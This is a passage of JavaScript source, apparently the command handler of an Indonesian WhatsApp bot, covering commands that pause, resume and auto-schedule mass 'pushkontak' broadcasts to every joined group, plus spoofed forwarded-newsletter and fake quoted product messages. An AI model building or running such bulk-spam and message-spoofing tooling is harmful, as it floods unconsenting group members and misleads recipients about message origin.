            text: `\`[⏸️] ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ3 ᴅɪᴊᴇᴅᴀ — ${pk3Sent} ɢʀᴜᴘ ᴛᴇʀᴋɪʀɪᴍ | ꜱɪꜱᴀ: ${pk3Groups.length - pk3Sent} | ᴋᴇᴛɪᴋ ${prefix}startpush ᴜɴᴛᴜᴋ ʟᴀɴᴊᴜᴛ\``,
            edit: pk3ProgMsg.key
          })
        } else {
          globalThis._pushPausedTargets = []
          await sock.sendMessage(jid, {
            text: `\`[✅] ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ3 ꜱᴇʟᴇꜱᴀɪ — ${pk3Sent} ɢʀᴜᴘ ʙᴇʀʜᴀꜱɪʟ | ❌ ${pk3Failed} ɢᴀɢᴀʟ\``,
            edit: pk3ProgMsg.key
          })
        }
        await reactDone()
        break
      }

      //---------------------[ JEDAPUSH ] -----------------------\\

      case 'jedapush': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

        if (!globalThis._pushRunning) {
          const noPushFakeQuoted = {
            key: { remoteJid: '0@s.whatsapp.net', fromMe: false, id: 'ELYNN_JEDAPUSH', participant: '0@s.whatsapp.net' },
            message: {
              productMessage: {
                product: {
                  productImage: { mimetype: 'image/jpeg', jpegThumbnail: Buffer.alloc(0) },
                  title: '乂 𝗣𝗨𝗦𝗛𝗞𝗢𝗡𝗧𝗔𝗞 𝗧𝗜𝗗𝗔𝗞 𝗔𝗞𝗧𝗜𝗙 乂',
                  description: '𝗧𝗶𝗱𝗮𝗸 𝗔𝗱𝗮 𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝘆𝗮𝗻𝗴 𝗕𝗲𝗿𝗷𝗮𝗹𝗮𝗻',
                  currencyCode: 'IDR', priceAmount1000: '0', retailerId: 'Elynn Network', productImageCount: 1
                },
                businessOwnerJid: '0@s.whatsapp.net'
              }
            }
          }

          const noPushBtn = new Button(sock)
          noPushBtn.setBody(`乂  *ꜱᴛᴀᴛᴜꜱ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ*\n\nꜱᴀᴀᴛ ɪɴɪ ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ʏᴀɴɢ ꜱᴇᴅᴀɴɢ ʙᴇʀᴊᴀʟᴀɴ.`)
          noPushBtn.setFooter('ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ꜱʏꜱᴛᴇᴍ')
          noPushBtn.addReply('🎯 𝗠𝘂𝗹𝗮𝗶 𝗣𝘂𝘀𝗵𝗸𝗼𝗻𝘁𝗮𝗸', `${prefix}pushkontak`)
          await noPushBtn.send(jid, { quoted: noPushFakeQuoted })
          break
        }

        globalThis._pushRunning = false
        const pjType = globalThis._pushPausedType || 'pushkontak'
        const pjSent = globalThis._pushPausedSent || 0
        const pjTotal = globalThis._pushPausedTotal || 0

        const pjFakeQuoted = {
          key: { remoteJid: '0@s.whatsapp.net', fromMe: false, id: 'ELYNN_JEDAPUSH_DONE', participant: '0@s.whatsapp.net' },
          message: {
            productMessage: {
              product: {
                productImage: { mimetype: 'image/jpeg', jpegThumbnail: Buffer.alloc(0) },
                title: '乂 𝗣𝗨𝗦𝗛𝗞𝗢𝗡𝗧𝗔𝗞 𝗗𝗜𝗝𝗘𝗗𝗔 乂',
                description: '𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝗗𝗶𝗵𝗲𝗻𝘁𝗶𝗸𝗮𝗻 𝗦𝗲𝗺𝗲𝗻𝘁𝗮𝗿𝗮',
                currencyCode: 'IDR', priceAmount1000: '0', retailerId: 'Elynn Network', productImageCount: 1
              },
              businessOwnerJid: '0@s.whatsapp.net'
            }
          }
        }

        let pjBody = `乂  *ʙʀᴏᴀᴅᴄᴀꜱᴛ ᴅɪᴊᴇᴅᴀ*\n\n`
        pjBody += `┌  ✦  *ᴅᴇᴛᴀɪʟ*\n`
        pjBody += `│  ◦ ᴛɪᴘᴇ: \`${pjType.toUpperCase()}\`\n`
        pjBody += `└  ◦ ᴘʀᴏɢʀᴇꜱꜱ: \`${pjSent}/${pjTotal}\` ᴛᴇʀᴋɪʀɪᴍ\n\n`
        pjBody += `ᴋʟɪᴋ ʟᴀɴᴊᴜᴛᴋᴀɴ ᴜɴᴛᴜᴋ ʀᴇꜱᴜᴍᴇ ᴅᴀʀɪ ᴘᴏꜱɪꜱɪ ᴛᴇʀᴀᴋʜɪʀ.`

        const pjBtn = new Button(sock)
        pjBtn.setBody(pjBody)
        pjBtn.setFooter('ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ᴘᴀᴜꜱᴇᴅ')
        pjBtn.addReply('▶️ 𝗟𝗮𝗻𝗷𝘂𝘁𝗸𝗮𝗻', `${prefix}startpush`)
        await pjBtn.send(jid, { quoted: pjFakeQuoted })
        await reactDone()
        break
      }

      //---------------------[ STARTPUSH ] -----------------------\\

      case 'startpush': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        if (globalThis._pushRunning) return reply(sock, jid, '> ⬣ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ꜱᴇᴅᴀɴɢ ʙᴇʀᴊᴀʟᴀɴ!', msg)

        const spTargets = globalThis._pushPausedTargets
        const spText    = globalThis._pushPausedText
        const spQuoted  = globalThis._pushPausedQuoted
        const spType    = globalThis._pushPausedType || 'pushkontak'

        if (!spTargets || spTargets.length === 0) {
          return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ꜱᴇꜱɪ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ʏᴀɴɢ ᴅɪᴊᴇᴅᴀ.', msg)
        }

        const spDelay = globalThis._pushDelay || 3000
        globalThis._pushRunning = true

        const spProgMsg = await sock.sendMessage(jid, {
          text: `\`[▶️] ᴍᴇʟᴀɴᴊᴜᴛᴋᴀɴ ${spType.toUpperCase()} — ${spTargets.length} ꜱɪꜱᴀ ᴛᴀʀɢᴇᴛ | ᴅᴇʟᴀʏ: ${spDelay}ms\``
        }, { quoted: msg })

        let spSent = 0, spFailed = 0
        for (const spTarget of spTargets) {
          if (!globalThis._pushRunning) {
            globalThis._pushPausedTargets = spTargets.slice(spSent)
            globalThis._pushPausedSent = (globalThis._pushPausedSent || 0) + spSent
            break
          }
          const spDestJid = spType === 'pushkontak3' ? spTarget.jid : spTarget
          try {
            if (spQuoted) {
              const spMsgType = Object.keys(spQuoted).find(k => k !== 'messageContextInfo')
              if (spMsgType) await sock.sendMessage(spDestJid, { forward: { key: { remoteJid: jid, id: 'quoted' }, message: spQuoted } })
            } else {
              await sock.sendMessage(spDestJid, {
                text: spText,
                contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
              })
            }
            spSent++
          } catch { spFailed++ }

          if (spSent % 5 === 0) {
            await sock.sendMessage(jid, { text: `\`[▶️] ʀᴇꜱᴜᴍᴇ: ${spSent}/${spTargets.length} | ❌ ${spFailed}\``, edit: spProgMsg.key })
          }
          await new Promise(r => setTimeout(r, spDelay))
        }

        globalThis._pushRunning = false
        if (spSent >= spTargets.length) {
          globalThis._pushPausedTargets = []
          await sock.sendMessage(jid, { text: `\`[✅] ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ꜱᴇʟᴇꜱᴀɪ — ${spSent} ᴛᴇʀᴋɪʀɪᴍ | ❌ ${spFailed} ɢᴀɢᴀʟ\``, edit: spProgMsg.key })
        } else {
          await sock.sendMessage(jid, { text: `\`[⏸️] ᴅɪᴊᴇᴅᴀ ʟᴀɢɪ — ${spSent} ᴛᴇʀᴋɪʀɪᴍ | ꜱɪꜱᴀ: ${spTargets.length - spSent}\``, edit: spProgMsg.key })
        }
        await reactDone()
        break
      }

      //---------------------[ AUTOPUSH ] -----------------------\\

      case 'autopush': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const apArg = (text || '').trim().toLowerCase()

        if (apArg === 'off') {
          if (globalThis._autoPushTimer) {
            clearInterval(globalThis._autoPushTimer)
            globalThis._autoPushTimer = null
          }
          globalThis._autoPushActive = false
          return reply(sock, jid, '> ✅ ᴀᴜᴛᴏᴘᴜꜱʜ ꜱᴜᴅᴀʜ `ᴅɪɴᴏɴᴀᴋᴛɪꜰᴋᴀɴ`', msg)
        }

        if (apArg === 'on') {
          if (!globalThis._pushDefaultText) {
            return reply(sock, jid, `\`[❌] ʙᴇʟᴜᴍ ᴀᴅᴀ ᴛᴇᴋꜱ ᴅᴇꜰᴀᴜʟᴛ. ꜱᴇᴛ ᴅᴜʟᴜ: ${prefix}settextpush <teks>\``, msg)
          }
          if (globalThis._autoPushTimer) clearInterval(globalThis._autoPushTimer)

          const apDelay = globalThis._pushDelay || 3000
          globalThis._autoPushActive = true
          globalThis._autoPushTimer = setInterval(async () => {
            try {
              const apChats = await sock.groupFetchAllParticipating()
              for (const [apGcJid] of Object.entries(apChats)) {
                if (!globalThis._autoPushActive) break
                try {
                  await sock.sendMessage(apGcJid, {
                    text: globalThis._pushDefaultText,
                    contextInfo: { isForwarded: true, forwardingScore: 999, forwardedNewsletterMessageInfo: { newsletterJid: config.channelId, newsletterName: config.channelName, serverMessageId: 143 } }
                  })
                } catch {}
                await new Promise(r => setTimeout(r, apDelay))
              }
            } catch {}
          }, apDelay * 50)

          await reply(sock, jid, `> 乂 *ᴀᴜᴛᴏᴘᴜꜱʜ*\n\n╭─[ ✦ *ᴀᴋᴛɪꜰ* ]\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`ᴊᴀʟᴀɴ ✅\`\n│ ⬡ ᴛᴇᴋꜱ : ${globalThis._pushDefaultText.slice(0, 50)}\n│ ⬡ ꜱɪᴋʟᴜꜱ : ꜱᴇᴛɪᴀᴘ ~${(apDelay * 50 / 1000).toFixed(0)} ᴅᴇᴛɪᴋ\n╰─⬣\n\n> ⌁ ɢᴜɴᴀᴋᴀɴ \`${prefix}autopush off\` ᴜɴᴛᴜᴋ ᴍᴀᴛɪᴋᴀɴ.`, msg)
          await reactDone()
          break
        }

        const apStatus = globalThis._autoPushActive ? 'ᴀᴋᴛɪꜰ ✅' : 'ɴᴏɴᴀᴋᴛɪꜰ ❌'

        const apFakeQuoted = {
          key: { remoteJid: '0@s.whatsapp.net', fromMe: false, id: 'ELYNN_AUTOPUSH', participant: '0@s.whatsapp.net' },
          message: {
            productMessage: {
              product: {
                productImage: { mimetype: 'image/jpeg', jpegThumbnail: Buffer.alloc(0) },
                title: '乂 𝗔𝗨𝗧𝗢𝗣𝗨𝗦𝗛 𝗦𝗧𝗔𝗧𝗨𝗦 乂',
                description: '𝗦𝘁𝗮𝘁𝘂𝘀 𝗦𝗰𝗵𝗲𝗱𝘂𝗹𝗲𝗿 𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝗢𝘁𝗼𝗺𝗮𝘁𝗶𝘀',
                currencyCode: 'IDR', priceAmount1000: '0', retailerId: 'Elynn Network', productImageCount: 1
              },
              businessOwnerJid: '0@s.whatsapp.net'
            }
          }
        }

        let apBody = `乂  *ᴀᴜᴛᴏᴘᴜꜱʜ*\n\n`
        apBody += `┌  ✦  *ꜱᴛᴀᴛᴜꜱ*\n`
        apBody += `│  ◦ ꜱᴛᴀᴛᴜꜱ: \`${apStatus}\`\n`
        apBody += `│  ◦ ᴛᴇᴋꜱ ᴅᴇꜰᴀᴜʟᴛ: ${globalThis._pushDefaultText ? globalThis._pushDefaultText.slice(0, 60) : '_(ʙᴇʟᴜᴍ ᴅɪꜱᴇᴛ)_'}\n`
        apBody += `└  ◦ ᴅᴇʟᴀʏ: \`${globalThis._pushDelay || 3000}ms\``

        const apBtn = new Button(sock)
        apBtn.setBody(apBody)
        apBtn.setFooter('ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ꜱʏꜱᴛᴇᴍ')
        apBtn.addReply('✅ 𝗡𝘆𝗮𝗹𝗮𝗸𝗮𝗻', `${prefix}autopush on`)
        apBtn.addReply('❌ 𝗠𝗮𝘁𝗶𝗸𝗮𝗻', `${prefix}autopush off`)
        await apBtn.send(jid, { quoted: apFakeQuoted })
        await reactDone()
        break
      }

      //---------------------[ SETDELAYPUSH ] -----------------------\\

      case 'setdelaypush': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const sdpVal = parseInt(text?.trim())

        if (!sdpVal || isNaN(sdpVal) || sdpVal < 500) {
          const sdpFakeQuoted = {
            key: { remoteJid: '0@s.whatsapp.net', fromMe: false, id: 'ELYNN_SETDELAYPUSH', participant: '0@s.whatsapp.net' },
            message: {
              productMessage: {
                product: {
                  productImage: { mimetype: 'image/jpeg', jpegThumbnail: Buffer.alloc(0) },
                  title: '乂 𝗦𝗘𝗧 𝗗𝗘𝗟𝗔𝗬 𝗣𝗨𝗦𝗛𝗞𝗢𝗡𝗧𝗔𝗞 乂',
                  description: '𝗔𝘁𝘂𝗿 𝗝𝗮𝗿𝗮𝗸 𝗪𝗮𝗸𝘁𝘂 𝗔𝗻𝘁𝗮𝗿 𝗞𝗶𝗿𝗶𝗺',
                  currencyCode: 'IDR', priceAmount1000: '0', retailerId: 'Elynn Network', productImageCount: 1
                },
                businessOwnerJid: '0@s.whatsapp.net'
              }
            }
          }

          let sdpBody = `乂  *ᴀᴛᴜʀ ᴅᴇʟᴀʏ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ*\n\n`
          sdpBody += `┌  ✦  *ꜱᴛᴀᴛᴜꜱ*\n`
          sdpBody += `│  ◦ ᴅᴇʟᴀʏ ꜱᴀᴀᴛ ɪɴɪ: \`${globalThis._pushDelay || 3000}ms\`\n`
          sdpBody += `├  ✦  *ᴄᴀʀᴀ ᴘᴀᴋᴀɪ*\n`
          sdpBody += `│  ◦ \`${prefix}setdelaypush <ms>\`\n`
          sdpBody += `│  ◦ ᴄᴏɴᴛᴏʜ: \`${prefix}setdelaypush 3000\`\n`
          sdpBody += `└  ◦ ⚠️ ᴍɪɴ ᴅᴇʟᴀʏ: 500ᴍꜱ`

          const sdpBtn = new Button(sock)
          sdpBtn.setBody(sdpBody)
          sdpBtn.setFooter('ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ᴅᴇʟᴀʏ ꜱᴇᴛᴛɪɴɢ')
          sdpBtn.addReply('⚡ 𝟯 𝗗𝗲𝘁𝗶𝗸', `${prefix}setdelaypush 3000`)
          sdpBtn.addReply('🕐 𝟱 𝗗𝗲𝘁𝗶𝗸', `${prefix}setdelaypush 5000`)
          sdpBtn.addReply('🐢 𝟴 𝗗𝗲𝘁𝗶𝗸', `${prefix}setdelaypush 8000`)
          await sdpBtn.send(jid, { quoted: sdpFakeQuoted })
          break
        }

        globalThis._pushDelay = sdpVal
        await reply(sock, jid, `> ✅ ᴅᴇʟᴀʏ ᴘᴜꜱʜᴋᴏɴᴛᴀᴋ ᴅɪꜱᴇᴛ ᴋᴇ \`${sdpVal}ms\``, msg)
        await reactDone()
        break
      }

      //---------------------[ SETTEXTPUSH ] -----------------------\\

      case 'settextpush': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const stpQuoted = Object.values(msg.message || {}).map(v => v?.contextInfo).find(c => c?.quotedMessage)?.quotedMessage || null
        const stpText = text?.trim() || (stpQuoted ? (stpQuoted.conversation || stpQuoted.extendedTextMessage?.text || null) : null)

        if (!stpText) {
          return reply(sock, jid,
            `*📝 ᴄᴀʀᴀ ꜱᴇᴛᴛᴇxᴛᴘᴜꜱʜ*\n\n` +
            `*ᴋɪʀɪᴍ ᴛᴇᴋꜱ:*\n\`${prefix}settextpush <teks>\`\n\n` +
            `*ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ:*\nʀᴇᴘʟʏ ᴘᴇꜱᴀɴ ʟᴀʟᴜ \`${prefix}settextpush\`\n\n` +
            `*ᴛᴇᴋꜱ ꜱᴀᴀᴛ ɪɴɪ:*\n${globalThis._pushDefaultText || '_(ʙᴇʟᴜᴍ ᴅɪꜱᴇᴛ)_'}`,
            msg)
        }

        globalThis._pushDefaultText = stpText

        const stpFakeQuoted = {
          key: { remoteJid: '0@s.whatsapp.net', fromMe: false, id: 'ELYNN_SETTEXTPUSH', participant: '0@s.whatsapp.net' },
          message: {
            productMessage: {
              product: {
                productImage: { mimetype: 'image/jpeg', jpegThumbnail: Buffer.alloc(0) },
                title: '乂 𝗧𝗘𝗞𝗦 𝗔𝗨𝗧𝗢𝗣𝗨𝗦𝗛 𝗗𝗜𝗦𝗘𝗧 乂',
                description: '𝗧𝗲𝗸𝘀 𝗗𝗲𝗳𝗮𝘂𝗹𝘁 𝗕𝗿𝗼𝗮𝗱𝗰𝗮𝘀𝘁 𝗕𝗲𝗿𝗵𝗮𝘀𝗶𝗹 𝗗𝗶𝘂𝗯𝗮𝗵',
                currencyCode: 'IDR', priceAmount1000: '0', retailerId: 'Elynn Network', productImageCount: 1
              },
              businessOwnerJid: '0@s.whatsapp.net'
            }
          }
        }

        let stpBody = `乂  *ʙᴇʀʜᴀꜱɪʟ*\n\n*ᴛᴇᴋꜱ ʙᴀʀᴜ:*\n${stpText.slice(0, 200)}`

        const stpBtn = new Button(sock)
        stpBtn.setBody(stpBody)
        stpBtn.setFooter('ꜱᴇᴛᴛᴇxᴛᴘᴜꜱʜ')
        stpBtn.addReply('🔁 𝗡𝘆𝗮𝗹𝗮𝗸𝗮𝗻 𝗔𝘂𝘁𝗼𝗽𝘂𝘀𝗵', `${prefix}autopush on`)
        await stpBtn.send(jid, { quoted: stpFakeQuoted })
        await reactDone()
        break
      }

      //---------------------[ > ] -----------------------\\

      case '>': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const _getterCode = text
        if (!_getterCode) return reply(sock, jid, '> ⬣ ᴄᴀʀᴀ: `> <ekspresi>`\n> ᴄᴏɴᴛᴏʜ: `> sock.user`', msg)
        try {
          let _getterResult = await eval(`(async () => (${_getterCode}))()`)
          if (typeof _getterResult !== 'string') _getterResult = util.inspect(_getterResult, { depth: 3, breakLength: 80 })
          if (_getterResult.length > 2000) _getterResult = _getterResult.slice(0, 2000) + '\n... (ᴛᴇʀᴘᴏᴛᴏɴɢ)'
          await reply(sock, jid, `> 乂 *ɢᴇᴛᴛᴇʀ*\n\n\`\`\`javascript\n${_getterResult}\n\`\`\``, msg)
        } catch (err) {
          await reply(sock, jid, `> ⬣ *ᴇʀʀᴏʀ*\n\`\`\`javascript\n${err.message}\n\`\`\``, msg)
        }
        await reactDone()
        break
      }

            //---------------------[ DEFAULT / SIMILARITY ] -----------------------\\

            default: {
        // ── Cek plugin registry dulu ──

        // ── Quoted: support semua tipe pesan (text, image, video, button reply, list reply, dll) ──
        const _commandMessageContent = unwrapMessageContent(msg.message)
        const _quotedCtxInfo = Object.values(_commandMessageContent || {})
          .map(v => v?.contextInfo).find(c => c?.quotedMessage) || null
        const _quotedMsg = _quotedCtxInfo?.quotedMessage || null
        const _quotedType = _quotedMsg ? Object.keys(_quotedMsg).find(k => k !== 'messageContextInfo') || null : null
        const _quotedText = _quotedMsg
          ? (_quotedMsg.conversation
            || _quotedMsg.extendedTextMessage?.text
            || _quotedMsg.imageMessage?.caption
            || _quotedMsg.videoMessage?.caption
            || _quotedMsg.documentMessage?.caption
            || _quotedMsg.buttonsResponseMessage?.selectedDisplayText
            || _quotedMsg.buttonsResponseMessage?.selectedButtonId
            || _quotedMsg.listResponseMessage?.singleSelectReply?.selectedRowId
            || _quotedMsg.listResponseMessage?.title
            || '')
          : ''
        const _quotedSenderRaw = _quotedCtxInfo?.participantAlt || _quotedCtxInfo?.participantPn || _quotedCtxInfo?.participant || _quotedCtxInfo?.remoteJid || null
        const _quotedSender = _quotedSenderRaw ? await normalizeLid(sock, _quotedSenderRaw) : null
        const _quotedKey = _quotedMsg ? {
          remoteJid: jid,
          fromMe: sameJid(_quotedSender || _quotedSenderRaw, [sock.user, sock.authState?.creds?.me]),
          id: _quotedCtxInfo?.stanzaId || '',
          participant: _quotedCtxInfo?.participant || _quotedSenderRaw || undefined,
          participantAlt: _quotedCtxInfo?.participantAlt || _quotedCtxInfo?.participantPn || undefined
        } : null
        const _quotedMessageInfo = _quotedMsg ? { key: _quotedKey, message: _quotedMsg } : null

        // ── sendSticker helper ──
        const sendSticker = async (sock, jid, source, quoted = null) => {
          const isUrl = typeof source === 'string' && source.startsWith('http')
          const content = isUrl ? { sticker: { url: source } } : { sticker: source }
          const opts = quoted ? { quoted } : {}
          return sock.sendMessage(jid, content, opts)
        }

        // ── sendDocument helper ──
        const sendDocument = async (sock, jid, source, mimetype, filename, caption = '', quoted = null) => {
          const isUrl = typeof source === 'string' && source.startsWith('http')
          const content = isUrl
            ? { document: { url: source }, mimetype, fileName: filename, caption }
            : { document: source, mimetype, fileName: filename, caption }
          const opts = quoted ? { quoted } : {}
          return sock.sendMessage(jid, content, opts)
        }

        // ── setPrefix: ubah prefix bot on-the-fly (persist ke database/botmode.json) ──
        const setPrefix = (newPrefix) => {
          return setGlobalPrefix(newPrefix)
        }

        const pluginHit = await runPlugin(cmd, {
          // ── Core ──
          sock, jid, sender, msg, args, text, cmd, prefix, reply,
          isOwnerMsg, isGroup, isAdmin, isBotAdmin, msgText,
          axios, config, util,

          // ── Send helpers ──
          sendImage, sendVideo, sendAudio,
          sendSticker, sendDocument, addExifToSticker,
          reactLoading, reactDone,

          // ── Rich / button / interactive — full access ──
          generateWAMessageFromContent,
          generateForwardMessageContent,
          proto,
          fakeEventCombo,

          // ── Prefix control ──
          setPrefix, getPrefix, isPrefixRequired, setPrefixMode,

          // ── Mode control (self/public) ──
          getBotMode, isSelfMode, setBotMode, getChatScope, setChatScope, isChatScopeAllowed,

          // ── Quoted — semua tipe pesan ──
          quoted: _quotedMsg,
          quotedKey: _quotedKey,
          quotedMessageInfo: _quotedMessageInfo,
          quotedText: _quotedText,
          quotedSender: _quotedSender,
          quotedType: _quotedType,
          getTargetJid: (m = msg) => getTargetJid(sock, m),
          normalizeLid: (j) => normalizeLid(sock, j),
          resolveJidAliases: (value) => resolveJidAliases(sock, value),
          findGroupParticipant: (participants, target) => findGroupParticipant(sock, participants, target),
          isGroupParticipantAdmin: (participants, target) => isGroupParticipantAdmin(sock, participants, target),
          getParticipantMentionJids,
          getGroupParticipantActionJid: (participants, target) => getGroupParticipantActionJid(sock, participants, target),
          getGroupAdminInfo: (groupJid = jid, groupSender = sender, sourceMsg = msg) => getGroupAdminInfo(sock, groupJid, groupSender, sourceMsg),

          // ── FS & system utils ──
          writeFileSync, readFileSync, unlinkSync, mkdirSync, existsSync, copyFileSync, readdirSync,
          execSync, pathToFileURL, path,

          // ── Database & RPG ──
          getUser, addExp, addGold, getLeaderboard, updateUser, addItem, removeItem,
          isSimilarityEnabled, setSimilarityEnabled,
          isOnlyDaftarEnabled, setOnlyDaftar, isRegistered, registerUser,
          getAllOwners, isOwner: isDynamicOwner, addOwner, delOwner, listOwners,
          isLimitEnabled, setLimitEnabled, getLimit, useLimit, setLimitAll, addLimitUser, delLimitUser, resetLimitUser, getDefaultLimit,

          // ── AI ──
          askGPT,
          pluginRegistry, categoryRegistry, getRegisteredCommands,

          // ── Game state ──
          gameState, fetchGame, hasActiveGame, getActiveGame, clearGame,
          buildGameCanvas, buildFamily100Canvas, buildCCSDCanvas, GAME_REWARDS, rollReward,
          reactSafe, getBullyLine,

          // ── Media utils ──
          searchYoutube, downloadYoutubeAudio,
          getImageUrlFromMsg,
        })
        if (pluginHit) break

        const similarityEnabled = isSimilarityEnabled()
        if (!similarityEnabled) break // similarity off = diam
        const suggestion = findClosestCommand(cmd)
        if (suggestion) {
          const senderNumber = normalizePhoneNumber(sender) || sender.split('@')[0]
          const nowSeconds = Math.floor(Date.now() / 1000)
          const fakeSuggestionQuoted = {
            key: {
              fromMe: false,
              participant: sender,
              remoteJid: jid,
              id: msg.key?.id || `ELYNN_SUGGEST_${Date.now()}`
            },
            // `pushName` bukan variabel lokal. Ambil langsung dari message
            // agar similarity handler tidak melempar ReferenceError.
            pushName: msg.pushName || 'User',
            message: {
              messageContextInfo: {
                messageSecret: Buffer.from(Array.from({ length: 32 }, () => Math.floor(Math.random() * 256)))
              },
              eventMessage: {
                name: `@${senderNumber} • ${prefix}${cmd}`,
                description: '𝗖𝗢𝗠𝗠𝗔𝗡𝗗 𝗧𝗜𝗗𝗔𝗞 𝗗𝗜𝗧𝗘𝗠𝗨𝗞𝗔𝗡 — 𝗘𝗟𝗬𝗡𝗡 𝗔𝗦𝗦𝗜𝗦𝗧𝗔𝗡𝗧',
                startTime: nowSeconds,
                endTime: nowSeconds + 3600,
                isCanceled: false,
                extraGuestsAllowed: false,
                location: {
                  name: 'ELYNN COMMAND ASSISTANT',
                  address: `Saran: ${prefix}${suggestion}`
                }
              }
            }
          }

          const btn2 = new ButtonV2(sock)
          const suggestionThumb = await getFastMenuThumbnail()
          if (suggestionThumb.length) {
            btn2.setMedia({
              headerType: 6,
              locationMessage: {
                degreesLatitude: 0,
                degreesLongitude: 0,
                name: '𝗲𝗹𝘆𝗻𝗻 𝗮𝗶',
                address: '𝗰𝗼𝗺𝗺𝗮𝗻𝗱 𝗮𝘀𝘀𝗶𝘀𝘁𝗮𝗻𝘁',
                jpegThumbnail: suggestionThumb
              }
            })
          } else {
            btn2.setMedia({ headerType: 1 })
          }

          btn2.setTitle('𝗲𝗹𝘆𝗻𝗻 𝗮𝗶')
          btn2.setSubtitle('𝗰𝗼𝗺𝗺𝗮𝗻𝗱 𝗮𝘀𝘀𝗶𝘀𝘁𝗮𝗻𝘁')
          btn2.setBody(
            `✦ *ᴘᴇʀɪɴᴛᴀʜ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ* ✦\n` +
            `ᴋᴇᴍᴜɴɢᴋɪɴᴀɴ ᴘᴇʀɪɴᴛᴀʜ ʏᴀɴɢ ᴋᴀᴍᴜ ᴄᴀʀɪ ᴀᴅᴀʟᴀʜ *${prefix}${suggestion}*.`
          )
          btn2.setFooter(
            `ɪɴᴘᴜᴛ ᴜꜱᴇʀ: ${prefix}${cmd}\n` +
            `ꜱᴀʀᴀɴ ꜱɪꜱᴛᴇᴍ: ${prefix}${suggestion}\n` +
            `ᴛᴇᴋᴀɴ ᴛᴏᴍʙᴏʟ ᴜɴᴛᴜᴋ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴄᴏᴍᴍᴀɴᴅ ʏᴀɴɢ ᴅɪꜱᴀʀᴀɴᴋᴀɴ.`
          )
          btn2.setContextInfo({ mentionedJid: [sender] })
          btn2.addPayload({
            messageContextInfo: {
              deviceListMetadata: {},
              deviceListMetadataVersion: 2
            }
          })
          btn2.addButton(
            `↪ 𝗝𝗔𝗟𝗔𝗡𝗞𝗔𝗡 ${prefix}${suggestion}`,
            `${prefix}${suggestion}`
          )

          await btn2.send(jid, { quoted: fakeSuggestionQuoted })
        }
        // similarity on tapi ga ada suggestion = diam juga
      }
    }

  } catch (err) {
    await reactDone().catch(() => {})
    const fullStack = err?.stack || err?.message || String(err)
    console.error(`[ERROR] Command ${cmd}:`, fullStack)
    reportCommandError(sock, { command: cmd || 'unknown', sender, jid, error: err })
    await reply(sock, jid, `> ⬣ *ᴇʀʀᴏʀ [${cmd}]*\n\`\`\`\n${String(err?.message || err).slice(0, 800)}\n\`\`\``, msg).catch(() => sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜰᴀᴛᴀʟ ᴘᴀᴅᴀ .${cmd}`, mentions: [sender] }, { quoted: msg }))
  }
}

export default processCommand
